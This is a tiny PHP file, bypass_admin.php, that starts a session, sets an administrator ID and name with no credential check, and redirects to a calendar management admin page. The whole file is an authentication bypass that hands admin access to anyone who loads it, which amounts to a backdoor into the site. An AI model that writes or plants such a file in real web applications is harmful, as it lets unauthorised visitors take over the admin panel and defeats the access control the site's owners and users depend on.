<?php
// bypass_admin.php
session_start();
$_SESSION['admin_id'] = 1;
$_SESSION['admin_name'] = 'Bypass Admin';
header('Location: admin/manage_calendar.php');
exit;
